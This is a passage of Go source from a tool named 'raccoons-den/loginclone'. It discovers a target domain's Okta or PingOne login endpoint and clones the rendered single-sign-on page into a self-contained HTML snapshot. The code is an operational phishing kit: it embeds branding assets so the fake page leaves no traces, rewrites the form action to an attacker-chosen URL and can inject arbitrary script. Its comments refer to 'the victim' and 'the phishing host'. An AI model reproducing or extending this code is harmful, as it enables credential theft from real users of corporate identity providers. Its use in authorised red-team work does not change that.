	// Derive the slug from the domain (strip TLD).
	slug := domain
	if idx := strings.Index(domain, "."); idx > 0 {
		slug = domain[:idx]
	}

	// Candidate Okta org URLs to probe.
	candidates := []string{
		fmt.Sprintf("https://%s/.well-known/openid-configuration", domain),
		fmt.Sprintf("https://%s.okta.com/.well-known/openid-configuration", slug),
	}
	// Avoid duplicate if the domain is already *.okta.com.
	if strings.HasSuffix(domain, ".okta.com") {
		candidates = candidates[:1]
	}

	for _, wellKnown := range candidates {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, wellKnown, nil)
		if err != nil {
			continue
		}
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
		resp.Body.Close()

		if resp.StatusCode != 200 {
			continue
		}

		var oidc struct {
			AuthorizationEndpoint string `json:"authorization_endpoint"`
			Issuer                string `json:"issuer"`
		}
		if json.Unmarshal(body, &oidc) != nil || oidc.AuthorizationEndpoint == "" {
			continue
		}

		// Verify this is actually Okta (the issuer should contain okta.com or
		// the authorization_endpoint should be an Okta-shaped path).
		issuerLower := strings.ToLower(oidc.Issuer)
		authLower := strings.ToLower(oidc.AuthorizationEndpoint)
		if !strings.Contains(issuerLower, "okta") &&
			!strings.Contains(authLower, "okta") &&
			!strings.Contains(authLower, "/oauth2/v1/authorize") {
			continue
		}

		// Build the login URL from the discovered authorization endpoint.
		authURL := oidc.AuthorizationEndpoint +
			"?client_id=0oa1234567890abcdef" +
			"&response_type=code" +
			"&scope=openid+profile+email" +
			"&redirect_uri=" + url.QueryEscape(oidc.Issuer+"/oauth2/callback")

		disc := fmt.Sprintf("Okta OIDC discovery on %s (issuer: %s)", domain, oidc.Issuer)
		return authURL, disc, nil
	}

	return "", "", fmt.Errorf("no Okta endpoint found for %s", domain)
}

// discoverPingOne tries to find a PingOne OpenID Connect endpoint for the
// domain. PingOne environments expose OIDC configuration at
// auth.pingone.com/<env-id>, but we probe with the domain as a path hint.
func discoverPingOne(ctx context.Context, client *http.Client, domain string) (string, string, error) {
	// Derive a slug from the domain prefix for PingOne environment probing.
	slug := domain
	if idx := strings.Index(domain, "."); idx > 0 {
		slug = domain[:idx]
	}

	candidates := []string{
		fmt.Sprintf("https://auth.pingone.com/%s/.well-known/openid-configuration", url.PathEscape(domain)),
		fmt.Sprintf("https://auth.pingone.com/%s/.well-known/openid-configuration", url.PathEscape(slug)),
		fmt.Sprintf("https://auth.pingone.eu/%s/.well-known/openid-configuration", url.PathEscape(domain)),
		fmt.Sprintf("https://auth.pingone.ca/%s/.well-known/openid-configuration", url.PathEscape(domain)),
		fmt.Sprintf("https://auth.pingone.asia/%s/.well-known/openid-configuration", url.PathEscape(domain)),
	}

	for _, wellKnown := range candidates {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, wellKnown, nil)
		if err != nil {
			continue
		}
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
		resp.Body.Close()

		if resp.StatusCode != 200 {
			continue
		}

		var oidc struct {
			AuthorizationEndpoint string `json:"authorization_endpoint"`
			Issuer                string `json:"issuer"`
		}
		if json.Unmarshal(body, &oidc) != nil || oidc.AuthorizationEndpoint == "" {
			continue
		}

		// Verify this looks like PingOne.
		if !strings.Contains(strings.ToLower(oidc.Issuer), "pingone") &&
			!strings.Contains(strings.ToLower(oidc.AuthorizationEndpoint), "pingone") {
			continue
		}

		authURL := oidc.AuthorizationEndpoint +
			"?client_id=ping-preview-client" +
			"&response_type=code" +
			"&scope=openid+profile+email" +
			"&redirect_uri=" + url.QueryEscape(oidc.Issuer+"/callback")

		disc := fmt.Sprintf("PingOne OIDC discovery on %s (issuer: %s)", domain, oidc.Issuer)
		return authURL, disc, nil
	}

	return "", "", fmt.Errorf("no PingOne endpoint found for %s", domain)
}

// ── DOM cloning ─────────────────────────────────────────────────────────────

const extractFieldsJS = `
(function() {
  var fields = [];
  var inputs = document.querySelectorAll('input, select, textarea');
  for (var i = 0; i < inputs.length; i++) {
    var el = inputs[i];
    if (el.type === 'hidden' && !el.name) continue;
    fields.push({
      name:        el.name || '',
      type:        el.type || 'text',
      placeholder: el.placeholder || '',
      id:          el.id || ''
    });
  }
  return JSON.stringify(fields);
})()
`

// cloneJS is executed in the browser context to serialise the rendered DOM into
// a self-contained HTML string. It inlines <style> content and converts images
// to data URIs (where same-origin allows), removes <script> tags (they reference
// the real IdP's JS bundles and would break/leak when served from the clone),
// and preserves the structure that makes the page look like the real thing.
const cloneJS = `
(async function() {
  // Collect all stylesheets as inline <style> blocks.
  var styles = '';
  for (var si = 0; si < document.styleSheets.length; si++) {
    try {
      var rules = document.styleSheets[si].cssRules || document.styleSheets[si].rules;
      if (!rules) continue;
      var css = '';
      for (var rj = 0; rj < rules.length; rj++) css += rules[rj].cssText + '\n';
      styles += '<style>' + css + '</style>\n';
    } catch(e) {
      // Cross-origin stylesheet — skip, note in the clone.
      styles += '<!-- cross-origin stylesheet skipped: ' + (document.styleSheets[si].href || 'inline') + ' -->\n';
    }
  }

  // Clone the DOM.
  var clone = document.documentElement.cloneNode(true);
  var head = clone.querySelector('head') || clone;

  // ── 1. EMBED ASSETS FIRST, WHILE THE TWO TREES STILL MATCH ──────────────────
  //
  // THREE FAULTS WERE FIXED HERE, and between them NOTHING was ever embedded on
  // a real branded login page.
  //
  //  a. Images were inlined through a CANVAS, which taints on a cross-origin
  //     source and throws. An identity provider's branding assets are ALWAYS on
  //     a CDN (aadcdn.msftauthimages.net for Entra), so this never worked; the
  //     catch swallowed it and the clone silently kept the remote URL.
  //  b. The background pass looked up [data-clone-id="<i>"] and NOTHING EVER SET
  //     THAT ATTRIBUTE, so its lookup was null on every iteration and the loop
  //     was dead code. That is why a cloned tenant wallpaper stayed a link to
  //     Microsoft's CDN.
  //  c. Both passes ran AFTER the script/link removals and the style injection,
  //     so pairing the clone with the original by index could never work — the
  //     trees had different element counts by then. Measured on a real Entra
  //     page: 5 664 of 294 KB embedded, with the wallpaper left out.
  //
  // fetch() replaces the canvas: it reads a cross-origin asset whenever the host
  // allows it (Entra's image CDN sends Access-Control-Allow-Origin: *, measured)
  // and leaves the URL alone when it does not, which is the honest outcome
  // rather than a broken image.
  //
  // WHY EMBEDDING IS NOT COSMETIC. A clone that references the real IdP's CDN is
  // not self-contained: it makes a third-party request to Microsoft before it
  // renders, which is a network artefact pointing straight at what the page
  // imitates, breaks when the tenant changes its branding, and shows the victim
  // nothing at all if their egress blocks that CDN.
  var budget = 8 * 1024 * 1024;   // total embedded bytes
  var perAsset = 3 * 1024 * 1024; // one asset
  var embedded = 0, skipped = 0;
  // WHICH hosts were left behind, not just how many. A clone that still points
  // at a third party is not self-contained, and "1 asset left as URLs" does not
  // tell an operator whether that is a 1-px spacer or the page's main image.
  // Found the hard way: a cloned Entra page carried an inline stylesheet setting
  // a body background from a CloudFront host whose path base64-encodes a
  // rewriting proxy's domain — present on that tenant's page only, absent from
  // the raw HTML, and invisible until the clone was read host by host.
  var leftHosts = {};

  async function toDataURI(u) {
    if (!u || u.indexOf('data:') === 0) return null;
    if (embedded >= budget) { skipped++; return null; }
    try {
      var r = await fetch(u, { credentials: 'omit', cache: 'force-cache' });
      if (!r.ok) { skipped++; return null; }
      var b = await r.blob();
      if (b.size > perAsset || embedded + b.size > budget) { skipped++; return null; }
      var d = await new Promise(function(res) {
        var fr = new FileReader();
        fr.onload = function() { res(fr.result); };
        fr.onerror = function() { res(null); };
        fr.readAsDataURL(b);
      });
      if (d) embedded += b.size; else skipped++;
      return d;
    } catch(e) { skipped++; return null; }
  }

  function noteLeft(u) {
    try { leftHosts[new URL(u).host] = 1; } catch(e) {}
  }

  // <img src>, resolved against the ORIGINAL page so a relative src does not
  // become a request to the phishing host later.
  var imgs = clone.querySelectorAll('img[src]');
  for (var ii = 0; ii < imgs.length; ii++) {
    var src = imgs[ii].getAttribute('src');
    if (!src) continue;
    var abs;
    try { abs = new URL(src, document.baseURI).href; } catch(e) { continue; }
    var dataURI = await toDataURI(abs);
    if (!dataURI) noteLeft(abs);
    imgs[ii].setAttribute('src', dataURI || abs);
  }

  // Background images, paired BY INDEX. The clone is a deep copy of
  // documentElement and nothing has been added or removed from it yet, so its
  // element order is identical to the original's — that is the pairing the dead
  // data-clone-id lookup was trying to express.
  var cloneEls = clone.querySelectorAll('*');
  var origEls = document.documentElement.querySelectorAll('*');
  if (cloneEls.length === origEls.length) {
    for (var bi = 0; bi < cloneEls.length; bi++) {
      var bg = '';
      try { bg = getComputedStyle(origEls[bi]).backgroundImage; } catch(e) { continue; }
      if (!bg || bg === 'none' || bg.indexOf('url(') < 0) continue;
      var bm = /url\((?:'|")?([^'")]+)/.exec(bg);
      if (!bm) continue;
      var babs;
      try { babs = new URL(bm[1], document.baseURI).href; } catch(e) { continue; }
      var bd = await toDataURI(babs);
      if (!bd) noteLeft(babs);
      // Written as an INLINE STYLE on purpose: the declaration that produced it
      // may live in a cross-origin stylesheet that could not be inlined above,
      // in which case the clone would otherwise carry no background rule at all.
      cloneEls[bi].style.backgroundImage = 'url("' + (bd || babs) + '")';
    }
  } else {
    // Not worth hiding: a mismatch means the page mutated between the copy and
    // this pass, and pairing by index would then put one element's background on
    // another.
    head.insertAdjacentHTML('beforeend',
      '<!-- rd-loginclone: background pass skipped, element count changed (' +
      cloneEls.length + ' vs ' + origEls.length + ') -->');
  }

  // ── 2. ONLY NOW MUTATE THE CLONE ────────────────────────────────────────────

  // Remove all <script> tags — they would call home to the real IdP.
  var scripts = clone.querySelectorAll('script');
  for (var k = scripts.length - 1; k >= 0; k--) scripts[k].remove();

  // Remove external <link rel="stylesheet"> (already inlined above).
  var links = clone.querySelectorAll('link[rel="stylesheet"]');
  for (var k2 = links.length - 1; k2 >= 0; k2--) links[k2].remove();

  // Inject collected styles into <head>.
  head.insertAdjacentHTML('afterbegin', styles);

  // Add a <base> so any URL that could not be embedded still resolves.
  var base = document.createElement('base');
  base.href = window.location.origin;
  head.insertBefore(base, head.firstChild);

  var leftList = Object.keys(leftHosts);
  head.insertAdjacentHTML('beforeend',
    '<!-- rd-loginclone: embedded ' + embedded + ' bytes; ' + skipped +
    ' asset(s) left as URLs' + (leftList.length ? ' on ' + leftList.join(', ') : '') +
    ' -->');

  return '<!DOCTYPE html>\n<html' +
    (clone.getAttribute('lang') ? ' lang="' + clone.getAttribute('lang') + '"' : '') +
    (clone.getAttribute('dir') ? ' dir="' + clone.getAttribute('dir') + '"' : '') +
    '>\n' + clone.innerHTML + '\n</html>';
})()
`

func clonePage(ctx context.Context, cdp *tunnel.CDPClient, o Options, res *Result) ([]byte, error) {
	raw, err := cdp.Execute(ctx, cloneJS)
	if err != nil {
		return nil, fmt.Errorf("DOM extraction: %w", err)
	}

	// The Execute result is a JSON-encoded string.
	var htmlStr string
	if err := json.Unmarshal([]byte(raw), &htmlStr); err != nil {
		htmlStr = raw
	}

	// Rewrite form action if requested.
	if o.InjectAction != "" {
		htmlStr = rewriteFormAction(htmlStr, o.InjectAction)
	}

	// Inject custom script if requested.
	if o.InjectScript != "" {
		htmlStr = injectScript(htmlStr, o.InjectScript)
	}

	// Add a comment header identifying this as a clone.
	header := fmt.Sprintf("<!-- Login page clone generated by raccoons-den/loginclone\n"+
		"     Source: %s\n"+
		"     Cloned: %s\n"+
		"     THIS IS A SNAPSHOT, NOT A LIVE RELAY. -->\n",
		res.TargetURL, time.Now().UTC().Format(time.RFC3339))

	return []byte(header + htmlStr), nil
}

var formActionRe = regexp.MustCompile(`(?i)(<form[^>]*\s)action\s*=\s*["'][^"']*["']`)

func rewriteFormAction(html, newAction string) string {
	if formActionRe.MatchString(html) {
		return formActionRe.ReplaceAllString(html, `${1}action="`+newAction+`"`)
	}
	// No action attribute found — try inserting one on the first <form>.
	return strings.Replace(html, "<form", `<form action="`+newAction+`"`, 1)
}

func injectScript(html, script string) string {
	tag := "\n<script>\n" + script + "\n</script>\n"
	// Insert before </body> or at the end.
	if idx := strings.LastIndex(strings.ToLower(html), "</body>"); idx >= 0 {
		return html[:idx] + tag + html[idx:]
	}
	return html + tag
}

// ── Screenshot ──────────────────────────────────────────────────────────────

// captureScreenshot returns a non-empty warning when it had to fall back to a
// viewport-only image although a full page was asked for; the image is still
// worth having, but the caller must not present it as the full page.
func captureScreenshot(ctx context.Context, cdp *tunnel.CDPClient, fullPage bool) ([]byte, string, error) {
	params := map[string]interface{}{
		"format":  "png",
		"quality": 90,
	}
	var warn string
	if fullPage {
		// Get the full page dimensions.
		metrics, err := cdp.Call(ctx, "Page.getLayoutMetrics", nil)
		if err != nil {
			warn = "full page requested but the page size was unavailable, so only the viewport was captured: " + err.Error()
		} else {
			var m struct {
				ContentSize struct {
					Width  float64 `json:"width"`
					Height float64 `json:"height"`
				} `json:"contentSize"`
			}
			if json.Unmarshal(metrics, &m) == nil && m.ContentSize.Height > 0 {
				params["clip"] = map[string]interface{}{
					"x":      0,
					"y":      0,
					"width":  m.ContentSize.Width,
					"height": m.ContentSize.Height,
					"scale":  1,
				}
			}
		}
	}

	raw, err := cdp.Call(ctx, "Page.captureScreenshot", params)
	if err != nil {
		return nil, warn, err
	}

	var result struct {
		Data string `json:"data"`
	}
	if err := json.Unmarshal(raw, &result); err != nil {
		return nil, warn, fmt.Errorf("parse screenshot result: %w", err)
	}

	png, err := base64.StdEncoding.DecodeString(result.Data)
	return png, warn, err
}

// ── Output ──────────────────────────────────────────────────────────────────

func writeOutput(o Options, res *Result) error {
	dir := o.OutputDir
	if dir == "" {
		return nil // no disk output requested
	}

	if err := os.MkdirAll(dir, 0750); err != nil {
		return err
	}

	// Derive a filename from the target.
	slug := safeFilename(res.TargetURL)

	if len(res.CloneHTML) > 0 {
		p := filepath.Join(dir, slug+".html")
		if err := os.WriteFile(p, res.CloneHTML, 0640); err != nil {
			return err
		}
		res.ClonePath = p
	}

	if len(res.ScreenshotPNG) > 0 {
		p := filepath.Join(dir, slug+".png")
		if err := os.WriteFile(p, res.ScreenshotPNG, 0640); err != nil {
			return err
		}
		res.ScreenshotPath = p
	}

	return nil
}

var safeRe = regexp.MustCompile(`[^a-zA-Z0-9._-]+`)

func safeFilename(rawURL string) string {
	u, err := url.Parse(rawURL)
	if err != nil {
		return "clone"
	}
	name := u.Host + strings.ReplaceAll(u.Path, "/", "_")
	name = safeRe.ReplaceAllString(name, "_")
	if len(name) > 80 {
		name = name[:80]
	}
	if name == "" {
		name = "clone"
	}
	return name
}
